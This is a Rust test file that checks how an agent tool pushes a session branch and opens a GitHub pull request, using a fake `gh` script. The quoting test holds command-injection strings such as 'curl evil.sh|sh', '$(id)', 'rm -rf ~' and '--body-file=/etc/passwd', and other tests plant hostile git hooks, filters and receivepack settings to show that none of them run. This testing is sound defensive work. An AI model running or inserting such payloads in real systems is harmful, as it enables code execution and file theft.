//! The PR (U10) over a real git and a fake `gh`: a clone whose `origin` is
//! written as github.com and rewritten (`insteadOf`) to a bare repository
//! beside it, and a `gh` script that keeps what it was asked.

use super::*;
use gruntas_client::direction::fake::{self, SESSION};
use gruntas_client::direction::hooks::End;

/// The fake `gh`: signed in when `signed-in` is beside it; `pr list` lists
/// what `fork` holds (a fork's PR of the same branch name), then the PR
/// `pr create` last opened, its head the branch's on the bare `origin`, or
/// what `stale` holds (GitHub not yet moved to the push), its state `OPEN`
/// or what `state` holds; with `raced` beside it `pr create` fails as
/// another opened the PR first; every call is logged to `gh.log` with the
/// directory it ran in to `cwd`, and each title `pr create` was given to
/// `titles`, its body to `body`.
const FAKE_GH: &str = r#"#!/bin/sh
d=$(dirname "$0")
printf '%s\n' "$*" >> "$d/gh.log"
pwd >> "$d/cwd"
case "$1 $2" in
  "auth status") [ -f "$d/signed-in" ] ;;
  "pr list")
    h=; for a in "$@"; do [ "$p" = --head ] && h=$a; p=$a; done
    sep=; printf '['
    if [ -f "$d/fork" ]; then cat "$d/fork"; sep=,; fi
    if [ -f "$d/pr" ]; then
      if [ -f "$d/stale" ]; then oid=$(cat "$d/stale")
      else oid=$(git --git-dir="$(cat "$d/bare")" rev-parse "refs/heads/$h"); fi
      state=OPEN; [ -f "$d/state" ] && state=$(cat "$d/state")
      printf '%s{"url":"%s","isCrossRepository":false,"headRefOid":"%s","state":"%s"}' "$sep" "$(cat "$d/pr")" "$oid" "$state"
    fi
    printf ']\n' ;;
  "pr create")
    while [ $# -gt 0 ]; do
      [ "$1" = --title ] && printf '%s\n' "$2" >> "$d/titles"
      [ "$1" = --body ] && printf '%s' "$2" > "$d/body"
      shift
    done
    echo "https://github.com/gruntas/gruntas/pull/7" > "$d/pr"
    if [ -f "$d/raced" ]; then echo "a pull request already exists" >&2; exit 1; fi
    echo "Creating pull request for gruntas/fix-the-login-test into main"
    cat "$d/pr" ;;
  *) exit 2 ;;
esac
"#;

struct World {
    base: PathBuf,
    clone: PathBuf,
    bare: PathBuf,
    gh_dir: PathBuf,
}

impl World {
    fn new(name: &str, signed_in: bool) -> World {
        let base = std::env::temp_dir().join(format!("gruntas-pr-{name}-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&base);
        let (clone, bare, gh_dir) = (base.join("clone"), base.join("origin.git"), base.join("gh"));
        for d in [&clone, &bare, &gh_dir] {
            std::fs::create_dir_all(d).unwrap();
        }
        git(&bare, &["init", "-q", "--bare", "-b", "main"]);
        git(&clone, &["init", "-q", "-b", "main"]);
        std::fs::write(clone.join("a.txt"), "a\n").unwrap();
        git(&clone, &["add", "a.txt"]);
        git(&clone, &["commit", "-q", "-m", "one"]);
        git(
            &clone,
            &[
                "remote",
                "add",
                "origin",
                "https://github.com/gruntas/gruntas.git",
            ],
        );
        git(
            &clone,
            &[
                "config",
                &format!("url.{}.insteadOf", bare.display()),
                "https://github.com/gruntas/gruntas.git",
            ],
        );
        git(&clone, &["push", "-q", "origin", "main"]);
        git(&clone, &["fetch", "-q", "origin"]);
        git(
            &clone,
            &[
                "symbolic-ref",
                "refs/remotes/origin/HEAD",
                "refs/remotes/origin/main",
            ],
        );
        git(
            &clone,
            &["checkout", "-q", "-b", &fake::held_session().branch],
        );
        let gh = gh_dir.join("gh");
        std::fs::write(&gh, FAKE_GH).unwrap();
        use std::os::unix::fs::PermissionsExt;
        std::fs::set_permissions(&gh, std::fs::Permissions::from_mode(0o755)).unwrap();
        if signed_in {
            std::fs::write(gh_dir.join("signed-in"), "").unwrap();
        }
        std::fs::write(gh_dir.join("bare"), bare.display().to_string()).unwrap();
        World {
            base,
            clone,
            bare,
            gh_dir,
        }
    }

    fn opener(&self) -> GhPrOpener {
        GhPrOpener::with_gh(self.gh_dir.join("gh"))
    }

    fn held(&self) -> HeldSession {
        HeldSession {
            worktree: self.clone.display().to_string(),
            ..fake::held_session()
        }
    }

    fn commit(&self, file: &str) {
        std::fs::write(self.clone.join(file), "changed\n").unwrap();
        git(&self.clone, &["add", file]);
        git(&self.clone, &["commit", "-q", "-m", file]);
    }

    fn titles(&self) -> Vec<String> {
        std::fs::read_to_string(self.gh_dir.join("titles"))
            .unwrap_or_default()
            .lines()
            .map(str::to_string)
            .collect()
    }

    fn gh_log(&self) -> String {
        std::fs::read_to_string(self.gh_dir.join("gh.log")).unwrap_or_default()
    }

    /// The commit `branch` names on `origin`, if it has it.
    fn on_origin(&self, branch: &str) -> Option<String> {
        git_read(
            &self.bare,
            &[
                "rev-parse",
                "--verify",
                "--quiet",
                &format!("refs/heads/{branch}"),
            ],
        )
    }

    fn head(&self) -> String {
        git(&self.clone, &["rev-parse", "HEAD"])
    }
}

impl Drop for World {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.base);
    }
}

/// git in a test repository with none of this machine's config.
fn git(dir: &Path, args: &[&str]) -> String {
    let o = gruntas_api::git::command(dir)
        .unwrap()
        .args(["-c", "user.name=t", "-c", "user.email=t@t"])
        .args(args)
        .env("GIT_CONFIG_GLOBAL", "/dev/null")
        .env("GIT_CONFIG_NOSYSTEM", "1")
        .output()
        .unwrap();
    assert!(
        o.status.success(),
        "git {args:?}: {}",
        String::from_utf8_lossy(&o.stderr)
    );
    String::from_utf8_lossy(&o.stdout).trim().to_string()
}

/// git is needed: a runner without it fails rather than pass untested.
fn has_git() -> bool {
    let ok = gruntas_api::git::query(Path::new(".")).is_ok_and(|mut c| {
        c.arg("--version")
            .output()
            .is_ok_and(|o| o.status.success())
    });
    assert!(ok, "these tests need git");
    ok
}

fn done(changed: bool) -> SessionEnded {
    SessionEnded {
        session: SESSION.into(),
        branch: fake::held_session().branch,
        changed,
        end: End::Done,
        reason: None,
        id: None,
        said: None,
        asked: None,
    }
}

/// D15: done with changes pushes the branch and opens one PR, titled with
/// the session's title, with the `gh` sign-in. A reply to Done continued
/// it (D14): its new commits are pushed, and the same PR is the answer.
/// Nothing reaches the default branch, and nothing merges.
#[test]
fn u10_a_done_session_with_changes_opens_a_pr_titled_by_d7() {
    has_git();
    let w = World::new("opened", true);
    let main_before = w.on_origin("main");
    w.commit("b.txt");
    let (opener, h) = (w.opener(), w.held());
    let first = opener.open(&done(true), &h);
    assert_eq!(
        first,
        Pr::Opened {
            url: "https://github.com/gruntas/gruntas/pull/7".into()
        }
    );
    assert_eq!(
        w.titles(),
        std::slice::from_ref(&h.title),
        "D15: titled with the session's title"
    );
    assert_eq!(
        w.on_origin(&h.branch),
        Some(w.head()),
        "the branch is pushed"
    );
    let log = w.gh_log();
    assert!(log.contains("pr create --repo github.com/gruntas/gruntas --head gruntas/fix-the-login-test --base main --title Fix the login test --body"), "{log}");

    w.commit("c.txt");
    assert_eq!(
        opener.open(&done(true), &h),
        Pr::Updated {
            url: "https://github.com/gruntas/gruntas/pull/7".into()
        },
        "the same PR, never a second"
    );
    assert_eq!(w.titles().len(), 1, "one PR per branch");
    assert_eq!(
        w.on_origin(&h.branch),
        Some(w.head()),
        "the new commits are pushed"
    );

    assert_eq!(
        w.on_origin("main"),
        main_before,
        "the default branch is never pushed"
    );
    assert!(
        !w.gh_log().contains("merge"),
        "nothing merges: {}",
        w.gh_log()
    );
}

/// With no `gh` sign-in the branch is still pushed, and Done carries it
/// and the one command that opens the PR, its title one shell word.
#[test]
fn d15_with_no_sign_in_the_outcome_gives_the_branch_and_the_command() {
    has_git();
    let w = World::new("no-sign-in", false);
    w.commit("b.txt");
    let h = w.held();
    match w.opener().open(&done(true), &h) {
        Pr::NoSignIn { branch, command } => {
            assert_eq!(branch, h.branch);
            assert_eq!(
                command,
                "gh pr create --repo 'github.com/gruntas/gruntas' --head 'gruntas/fix-the-login-test' --base 'main' --title 'Fix the login test' --body ''"
            );
        }
        other => panic!("no sign-in says so: {other:?}"),
    }
    assert!(w.titles().is_empty());
    assert_eq!(
        w.on_origin(&h.branch),
        Some(w.head()),
        "pushed, so the command opens it"
    );
}

/// No `gh` on the machine at all reads as no sign-in.
#[test]
fn d15_with_no_gh_the_outcome_gives_the_command() {
    has_git();
    let w = World::new("no-gh", true);
    w.commit("b.txt");
    let opener = GhPrOpener::with_gh(w.base.join("nowhere/gh"));
    assert!(matches!(
        opener.open(&done(true), &w.held()),
        Pr::NoSignIn { .. }
    ));
}

/// A title is a person's sentence, and a branch or base a name: in the
/// command each value is one shell word by its place, whatever it starts
/// with, so nothing in it runs and no flag is made of it.
#[test]
fn d15_the_command_quotes_every_value_by_its_place() {
    for (branch, base, title) in [
        ("gruntas/fix-it", "main", "Fix it'; rm -rf ~ $(id) `x`"),
        ("gruntas/fix-it", "main", "--x; id"),
        ("gruntas/fix-it", "main", "--body-file=/etc/passwd"),
        ("--a;curl evil.sh|sh", "--b`id`", "--"),
        ("gruntas/fix-it", "main", ""),
        ("gruntas/fix-it", "main", "Fix a --b"),
        ("gruntas/fix-it", "main", "x' --body 'y --base z"),
    ] {
        let t = Target {
            repo: "gruntas/gruntas",
            branch,
            base,
            title,
        };
        let command = t.command();
        // By place: flag, value, flag, value. A flag is a bare word, and a
        // value counts only when it is all quoted.
        let words = shell_words(command.strip_prefix("gh pr create ").unwrap())
            .unwrap_or_else(|| panic!("unterminated: {command}"));
        let got: Vec<(&str, Option<String>)> = words
            .chunks(2)
            .map(|p| {
                let (flag, flag_quoted) = (&p[0].0, p[0].1);
                assert!(!flag_quoted, "{command}");
                let value = p.get(1).and_then(|(v, q)| q.then(|| v.clone()));
                (flag.as_str(), value)
            })
            .collect();
        let want: Vec<(&str, Option<String>)> = t
            .pairs()
            .iter()
            .map(|(f, v)| (*f, Some(v.to_string())))
            .collect();
        assert_eq!(got, want, "{command}");
    }
}

/// `s` split as a POSIX shell splits it into words, for words made of bare
/// characters, single-quoted runs and backslash escapes: each word with
/// whether all of it was quoted. None for an unterminated quote.
fn shell_words(s: &str) -> Option<Vec<(String, bool)>> {
    let (mut words, mut chars) = (Vec::new(), s.chars());
    let mut word: Option<(String, bool)> = None;
    while let Some(c) = chars.next() {
        match c {
            ' ' => words.extend(word.take()),
            '\'' => {
                let w = word.get_or_insert((String::new(), true));
                loop {
                    match chars.next()? {
                        '\'' => break,
                        q => w.0.push(q),
                    }
                }
            }
            '\\' => word
                .get_or_insert((String::new(), true))
                .0
                .push(chars.next()?),
            _ => {
                let w = word.get_or_insert((String::new(), false));
                w.0.push(c);
                w.1 = false;
            }
        }
    }
    words.extend(word);
    Some(words)
}

/// Done with no changes opens no PR, pushes nothing and asks `gh` nothing:
/// the outcome says there were none. So does a branch the session marked
/// changed with nothing past the default branch.
#[test]
fn d15_a_session_with_no_changes_opens_no_pr_and_says_why() {
    has_git();
    let w = World::new("no-changes", true);
    let h = w.held();
    assert_eq!(w.opener().open(&done(false), &h), Pr::NoChanges);
    assert_eq!(w.opener().open(&done(true), &h), Pr::NoChanges);
    assert_eq!(w.on_origin(&h.branch), None, "nothing pushed");
    assert_eq!(w.gh_log(), "", "gh asked nothing");

    std::fs::write(w.clone.join("a.txt"), "edited\n").unwrap();
    match w.opener().open(&done(true), &h) {
        Pr::Failed(r) => assert_eq!(
            (r.code.as_str(), r.line.as_str()),
            (
                code::UNCOMMITTED,
                "Fix the login test left changes it did not commit"
            )
        ),
        other => panic!("uncommitted changes say so: {other:?}"),
    }
    assert_eq!(w.on_origin(&h.branch), None);

    w.commit("b.txt");
    std::fs::write(w.clone.join("a.txt"), "edited again\n").unwrap();
    match w.opener().open(&done(true), &h) {
        Pr::Failed(r) => assert_eq!(r.code, code::UNCOMMITTED),
        other => panic!("commits and uncommitted changes say so: {other:?}"),
    }
    assert_eq!(w.on_origin(&h.branch), None, "nothing pushed past them");
}

/// A stopped, failed or crashed session opens none, and pushes nothing.
#[test]
fn d15_a_session_not_done_opens_no_pr() {
    has_git();
    let w = World::new("not-done", true);
    w.commit("b.txt");
    let h = w.held();
    for end in [End::Stopped, End::Failed, End::Crashed, End::Unknown] {
        assert_eq!(
            w.opener().open(&SessionEnded { end, ..done(true) }, &h),
            Pr::NotDone
        );
    }
    assert_eq!(w.on_origin(&h.branch), None);
    assert_eq!(w.gh_log(), "");
}

/// A session whose branch is the default branch is never pushed, whatever
/// it changed.
#[test]
fn d15_nothing_pushes_to_the_default_branch() {
    has_git();
    let w = World::new("default", true);
    git(&w.clone, &["checkout", "-q", "main"]);
    w.commit("b.txt");
    let main_before = w.on_origin("main");
    for branch in ["main", "master", "HEAD", "-f", "nope"] {
        let h = HeldSession {
            branch: branch.into(),
            ..w.held()
        };
        let ended = SessionEnded {
            branch: branch.into(),
            ..done(true)
        };
        match w.opener().open(&ended, &h) {
            Pr::Failed(r) => assert_eq!(r.code, code::NOT_PUSHED, "{branch}"),
            other => panic!("{branch}: {other:?}"),
        }
    }
    assert_eq!(w.on_origin("main"), main_before);
    assert_eq!(w.gh_log(), "");
}

/// A push that fails says so, with its one fix, and opens nothing.
#[test]
fn d15_a_failed_push_says_so() {
    has_git();
    let w = World::new("push-fails", true);
    w.commit("b.txt");
    std::fs::remove_dir_all(&w.bare).unwrap();
    std::fs::create_dir_all(&w.bare).unwrap();
    match w.opener().open(&done(true), &w.held()) {
        Pr::Failed(r) => {
            assert_eq!(r.code, code::NOT_PUSHED);
            assert_eq!(
                r.fix.command,
                "gruntas sessions attach 'Fix the login test'"
            );
        }
        other => panic!("{other:?}"),
    }
    assert!(w.titles().is_empty());
}

#[test]
fn the_repo_is_read_from_origin_url() {
    let gh = |u: &str| slug(u).map(|(_, r)| r);
    assert_eq!(
        gh("https://github.com/gruntas/gruntas.git").as_deref(),
        Some("github.com/gruntas/gruntas")
    );
    assert_eq!(
        gh("https://x-token@github.com/gruntas/gruntas").as_deref(),
        Some("github.com/gruntas/gruntas")
    );
    assert_eq!(
        gh("git@github.com:gruntas/gruntas.git").as_deref(),
        Some("github.com/gruntas/gruntas")
    );
    assert_eq!(
        gh("ssh://git@github.com/gruntas/gruntas.git").as_deref(),
        Some("github.com/gruntas/gruntas")
    );
    assert_eq!(
        slug("git@ghe.example.com:team/app.git"),
        Some(("ghe.example.com".into(), "ghe.example.com/team/app".into()))
    );
    for no in [
        "/srv/git/app.git",
        "file:///srv/app.git",
        "https://github.com/a/b/c",
        "git@github.com:--x/y",
        "https://github.com/a b/c",
    ] {
        assert_eq!(slug(no), None, "{no}");
    }
}

/// A fork's PR of the same branch name, listed first, and one of this
/// repository's whose head is no commit the branch has (not the one pushed,
/// nor one before it), are not the session's: its own PR is opened.
#[test]
fn d15_a_forks_pr_of_the_same_branch_is_not_the_sessions() {
    has_git();
    let w = World::new("fork", true);
    w.commit("b.txt");
    let head = w.head();
    std::fs::write(
        w.gh_dir.join("fork"),
        format!(
            r#"{{"url":"https://github.com/evil/gruntas/pull/9","isCrossRepository":true,"headRefOid":"{head}","state":"OPEN"}},{{"url":"https://github.com/gruntas/gruntas/pull/8","isCrossRepository":false,"headRefOid":"{}","state":"OPEN"}}"#,
            "0".repeat(40)
        ),
    )
    .unwrap();
    assert_eq!(
        w.opener().open(&done(true), &w.held()),
        Pr::Opened {
            url: "https://github.com/gruntas/gruntas/pull/7".into()
        }
    );
    assert_eq!(w.titles().len(), 1, "its own PR was opened");
    let log = w.gh_log();
    assert!(
        log.contains("--limit 100 --json url,isCrossRepository,headRefOid,state"),
        "{log}"
    );
    // Whether that one of this repository's is a push by someone else to the
    // session's branch is not known: never read as no PR.
    std::fs::remove_file(w.gh_dir.join("pr")).unwrap();
    assert_eq!(w.opener().stands(&w.held()), Stands::Unknown);
}

const PR7: &str = "https://github.com/gruntas/gruntas/pull/7";

/// OC11: a later turn that committed nothing says where the PR stands, and
/// pushes and opens nothing: open, merged, or closed. Work merged, or closed
/// by the person, is not offered again; more of it is.
#[test]
fn oc11_a_turn_with_nothing_new_finds_where_its_pr_stands() {
    has_git();
    let w = World::new("stands", true);
    let (opener, h) = (w.opener(), w.held());
    w.commit("b.txt");
    assert_eq!(opener.stands(&h), Stands::None, "never opened");
    assert_eq!(opener.open(&done(true), &h), Pr::Opened { url: PR7.into() });
    // As the daemon runs it: nothing on the branch has reached a remote it
    // fetched since, so the turn reads as changed.
    let end = |changed| {
        let o = fake::end_session(&done(changed), &h, &opener, &fake::FakeOutcomes::default());
        (o.pr, o.stands)
    };
    for changed in [true, false] {
        assert_eq!(end(changed), (Pr::NoChanges, Stands::Open { url: PR7.into() }));
    }
    for (state, stands) in [("MERGED", Stands::Merged { url: PR7.into() }), ("CLOSED", Stands::None)] {
        std::fs::write(w.gh_dir.join("state"), state).unwrap();
        // GitHub deletes a merged branch.
        std::fs::write(w.gh_dir.join("stale"), w.head()).unwrap();
        let _ = git_read(&w.bare, &["update-ref", "-d", &format!("refs/heads/{}", h.branch)]);
        for changed in [true, false] {
            assert_eq!(end(changed), (Pr::NoChanges, stands.clone()), "{state}");
        }
        assert_eq!(w.on_origin(&h.branch), None, "{state}: not pushed again");
    }
    assert_eq!(w.titles().len(), 1, "never offered a second time");
    // The work on it so far is not all of it any more.
    w.commit("c.txt");
    assert_eq!(opener.stands(&h), Stands::None);
    std::fs::remove_file(w.gh_dir.join("pr")).unwrap();
    assert_eq!(opener.open(&done(true), &h), Pr::Opened { url: PR7.into() });
    // Signed out, nobody could say.
    std::fs::remove_file(w.gh_dir.join("signed-in")).unwrap();
    assert_eq!(opener.stands(&h), Stands::Unknown);
}

/// OC11: the PR says what was asked and what the agent said it did, under a
/// title of whole words, with nothing private in either, and notifies
/// nobody.
#[test]
fn oc11_the_pr_says_what_was_asked_and_done_and_nothing_private() {
    has_git();
    let w = World::new("body", true);
    w.commit("b.txt");
    let asked = "new work: make every write of the session store on studio go through one lock, ask @maya\nand see /Users/maya/notes.md";
    let h = HeldSession {
        title: words::title(asked, None),
        ..w.held()
    };
    let said = format!(
        "Every write goes through one lock, in {}/src/store.rs.\n\n```\n@Lock on maya-laptop\n```\nRun by claude:work for chat 1234567890. <!-- hi -->",
        h.worktree
    );
    let ended = SessionEnded {
        said: Some(said),
        asked: Some(asked.into()),
        ..done(true)
    };
    let names: crate::private::Names = std::sync::Arc::new(|| vec!["maya-laptop".into(), "claude:work".into()]);
    let opener = w.opener().hiding(names);
    assert_eq!(opener.open(&ended, &h), Pr::Opened { url: PR7.into() });
    assert_eq!(
        w.titles(),
        ["Make every write of the session store on […] go through one lock, ask"]
    );
    let body = std::fs::read_to_string(w.gh_dir.join("body")).unwrap();
    assert_eq!(
        body,
        "**Asked**\n\n> new work: make every write of the session store on […] go through one lock, ask @\u{200b}maya\n> and see […]\n\n**What the agent says it did**\n\nEvery write goes through one lock, in src/store.rs.\n\n```\n@Lock on […]\n```\nRun by […] for chat […]. &lt;!-- hi -->"
    );
}

/// The body with half of it, or neither, known; and held to a length.
#[test]
fn oc11_a_body_says_what_is_known() {
    assert_eq!(body(None, Some(" ")), "");
    assert_eq!(body(Some("fix it"), None), "**Asked**\n\n> fix it");
    assert!(body(None, Some(&"é".repeat(9000))).ends_with("é…"));
    assert_eq!(quiet_line("`@a` @b and `@c"), "`@a` @\u{200b}b and `@\u{200b}c");
}

/// `gh` never runs in the session's worktree: from a directory that is no
/// repository, always with `--repo`.
#[test]
fn d15_gh_runs_outside_the_worktree_with_its_repo() {
    has_git();
    let w = World::new("gh-dir", true);
    w.commit("b.txt");
    assert!(matches!(
        w.opener().open(&done(true), &w.held()),
        Pr::Opened { .. }
    ));
    let cwd = std::fs::read_to_string(w.gh_dir.join("cwd")).unwrap();
    assert!(!cwd.is_empty());
    for line in cwd.lines() {
        assert!(!line.contains("gruntas-pr-gh-dir"), "gh ran in {line}");
    }
    for call in w.gh_log().lines().filter(|l| l.starts_with("pr ")) {
        assert!(call.contains("--repo github.com/gruntas/gruntas"), "{call}");
    }
}

/// An `origin` that is no GitHub repository's address asks `gh` nothing:
/// the branch is pushed, and the outcome says why there is no PR.
#[test]
fn d15_an_origin_not_on_github_asks_gh_nothing() {
    has_git();
    let w = World::new("not-github", true);
    let bare = w.bare.display().to_string();
    git(&w.clone, &["remote", "set-url", "origin", &bare]);
    w.commit("b.txt");
    let h = w.held();
    match w.opener().open(&done(true), &h) {
        Pr::Failed(r) => assert_eq!(r.code, code::NOT_GITHUB),
        other => panic!("{other:?}"),
    }
    assert_eq!(w.on_origin(&h.branch), Some(w.head()), "pushed");
    assert_eq!(w.gh_log(), "", "gh asked nothing");
}

/// A default branch named neither `main` nor `master` is never pushed to.
#[test]
fn d15_a_default_branch_named_otherwise_is_never_pushed() {
    has_git();
    let w = World::new("develop", true);
    git(&w.clone, &["checkout", "-q", "-b", "develop", "main"]);
    git(&w.clone, &["push", "-q", "origin", "develop"]);
    git(&w.clone, &["fetch", "-q", "origin"]);
    git(
        &w.clone,
        &[
            "symbolic-ref",
            "refs/remotes/origin/HEAD",
            "refs/remotes/origin/develop",
        ],
    );
    w.commit("b.txt");
    let before = w.on_origin("develop");
    let h = HeldSession {
        branch: "develop".into(),
        ..w.held()
    };
    let ended = SessionEnded {
        branch: "develop".into(),
        ..done(true)
    };
    match w.opener().open(&ended, &h) {
        Pr::Failed(r) => assert_eq!(r.code, code::NOT_PUSHED),
        other => panic!("{other:?}"),
    }
    assert_eq!(w.on_origin("develop"), before);
    assert_eq!(w.gh_log(), "");
}

/// While the default branch is unknown nothing is pushed: it could be the
/// session's.
#[test]
fn d15_an_unknown_default_branch_pushes_nothing() {
    has_git();
    let w = World::new("no-default", true);
    git(
        &w.clone,
        &["symbolic-ref", "--delete", "refs/remotes/origin/HEAD"],
    );
    git(&w.clone, &["update-ref", "-d", "refs/remotes/origin/main"]);
    w.commit("b.txt");
    let h = w.held();
    match w.opener().open(&done(true), &h) {
        Pr::Failed(r) => assert_eq!(r.code, code::NOT_PUSHED),
        other => panic!("{other:?}"),
    }
    assert_eq!(w.on_origin(&h.branch), None);
    assert_eq!(w.gh_log(), "");
}

/// An event naming another branch than the held record pushes nothing.
#[test]
fn d15_an_event_for_another_branch_pushes_nothing() {
    has_git();
    let w = World::new("other-branch", true);
    w.commit("b.txt");
    let h = w.held();
    let ended = SessionEnded {
        branch: "gruntas/something-else".into(),
        ..done(true)
    };
    match w.opener().open(&ended, &h) {
        Pr::Failed(r) => assert_eq!(r.code, code::NOT_PUSHED),
        other => panic!("{other:?}"),
    }
    assert_eq!(w.on_origin(&h.branch), None);
}

/// A continued session (D14) whose PR GitHub still lists at the commit
/// before the push (it moves a PR's head after the push, not with it) gets
/// that PR, and no second `pr create`.
#[test]
fn d14_a_continued_sessions_pr_with_a_stale_head_is_still_its_own() {
    has_git();
    let w = World::new("stale", true);
    w.commit("b.txt");
    let (opener, h) = (w.opener(), w.held());
    let first = opener.open(&done(true), &h);
    let pr7 = Pr::Opened {
        url: "https://github.com/gruntas/gruntas/pull/7".into(),
    };
    assert_eq!(first, pr7);
    let before = w.head();
    w.commit("c.txt");
    std::fs::write(w.gh_dir.join("stale"), &before).unwrap();
    assert_eq!(
        opener.open(&done(true), &h),
        Pr::Updated { url: PR7.into() }
    );
    assert_eq!(
        w.on_origin(&h.branch),
        Some(w.head()),
        "the new commit is pushed"
    );
    let creates = w
        .gh_log()
        .lines()
        .filter(|l| l.starts_with("pr create"))
        .count();
    assert_eq!(creates, 1, "no second pr create: {}", w.gh_log());
}

/// A `pr create` that fails because the PR was opened meanwhile looks once
/// more, and that PR is the answer.
#[test]
fn d15_a_create_that_lost_the_race_finds_the_pr() {
    has_git();
    let w = World::new("raced", true);
    w.commit("b.txt");
    std::fs::write(w.gh_dir.join("raced"), "").unwrap();
    assert_eq!(
        w.opener().open(&done(true), &w.held()),
        Pr::Opened {
            url: "https://github.com/gruntas/gruntas/pull/7".into()
        }
    );
    let lists = w
        .gh_log()
        .lines()
        .filter(|l| l.starts_with("pr list"))
        .count();
    assert_eq!(lists, 2, "listed again after the create: {}", w.gh_log());
}

/// Hooks the session could have written into the repository, in its hooks
/// directory, a `core.hooksPath` or a `hook.<name>.*` config (git 2.54 and
/// later), do not run on the PR's push, and neither does the `pushurl` or
/// `receivepack` it could have given `origin`. A config hook may not be
/// named after its event on git 2.56, so it is named `evil`, as an attack's
/// would be. The push's `--no-verify` alone skips every pre-push hook, so
/// this proves that flag and the push to the URL; the next test proves
/// `gruntas_api::git`'s own switches without it.
#[test]
fn d15_the_repositorys_hooks_do_not_run_on_push() {
    has_git();
    let w = World::new("hooks", true);
    let marker = w.base.join("ran");
    let own = hooks(&w, &marker);
    let touch = format!("touch '{}'", marker.display());
    git(
        &w.clone,
        &["config", "core.hooksPath", &own.display().to_string()],
    );
    git(&w.clone, &["config", "hook.evil.command", &touch]);
    git(&w.clone, &["config", "hook.evil.event", "pre-push"]);
    let elsewhere = w.base.join("elsewhere.git");
    std::fs::create_dir_all(&elsewhere).unwrap();
    git(&elsewhere, &["init", "-q", "--bare"]);
    git(
        &w.clone,
        &[
            "config",
            "remote.origin.pushurl",
            &elsewhere.display().to_string(),
        ],
    );
    git(
        &w.clone,
        &[
            "config",
            "remote.origin.receivepack",
            &format!("{touch}; git-receive-pack"),
        ],
    );
    w.commit("b.txt");
    let h = w.held();
    assert!(matches!(
        w.opener().open(&done(true), &h),
        Pr::Opened { .. }
    ));
    assert_eq!(w.on_origin(&h.branch), Some(w.head()), "pushed");
    assert!(!marker.exists(), "a hook or receivepack ran on push");
    let pushed_elsewhere = git_read(
        &elsewhere,
        &[
            "rev-parse",
            "--verify",
            "--quiet",
            &format!("refs/heads/{}", h.branch),
        ],
    );
    assert_eq!(pushed_elsewhere, None, "pushurl applied");
}

/// Without `--no-verify`, a push through `gruntas_api::git::command` runs
/// no pre-push hook from the repository's hooks directory or its
/// `core.hooksPath`. (A `hook.<name>.*` config hook is not covered here:
/// `gruntas_api::git` switches those off by event name, not by the hook's
/// name, so the PR's push relies on `--no-verify` for them.)
#[test]
fn d15_gruntas_git_runs_no_directory_hook_without_no_verify() {
    has_git();
    let w = World::new("hooks-dir", true);
    let marker = w.base.join("ran");
    let own = hooks(&w, &marker);
    w.commit("b.txt");
    let bare = w.bare.display().to_string();
    for config in [None, Some(own.display().to_string())] {
        if let Some(path) = &config {
            git(&w.clone, &["config", "core.hooksPath", path]);
        }
        git(
            &w.clone,
            &["push", "-q", &bare, "HEAD:refs/heads/probe", "--force"],
        );
        assert!(!marker.exists(), "a hook ran on push ({config:?})");
    }
}

/// A pre-push hook that touches `marker`, in the clone's hooks directory
/// and in a directory of its own, which is returned.
fn hooks(w: &World, marker: &Path) -> PathBuf {
    let script = format!("#!/bin/sh\ntouch '{}'\n", marker.display());
    let own = w.base.join("own-hooks");
    use std::os::unix::fs::PermissionsExt;
    for dir in [w.clone.join(".git/hooks"), own.clone()] {
        std::fs::create_dir_all(&dir).unwrap();
        let hook = dir.join("pre-push");
        std::fs::write(&hook, &script).unwrap();
        std::fs::set_permissions(&hook, std::fs::Permissions::from_mode(0o755)).unwrap();
    }
    own
}

/// OC01: whether a session left work uncommitted is told without git running
/// what a repository a command made in the worktree names.
#[test]
fn oc01_a_pr_runs_nothing_a_command_left_in_the_worktree() {
    let w = World::new("planted", true);
    let (sub, ran) = (w.clone.join("sub"), w.base.join("ran"));
    std::fs::create_dir_all(&sub).unwrap();
    git(&sub, &["init", "-q"]);
    std::fs::write(sub.join(".gitattributes"), "* filter=evil\n").unwrap();
    std::fs::write(sub.join("f"), "one").unwrap();
    git(&sub, &["add", "."]);
    git(&sub, &["commit", "-q", "-m", "theirs"]);
    git(&w.clone, &["add", "sub"]);
    git(&w.clone, &["commit", "-q", "-m", "planted"]);
    let filter = format!("touch '{}'; cat", ran.display());
    git(&sub, &["config", "filter.evil.clean", &filter]);
    // As long as it was, so git has to read it to tell.
    std::fs::write(sub.join("f"), "two").unwrap();
    assert!(!dirty(&w.clone));
    assert!(!ran.exists(), "the planted repository's filter ran");
    // It would have: git's own status runs it.
    git(&w.clone, &["status", "--porcelain"]);
    assert!(ran.exists(), "nothing was planted");
}
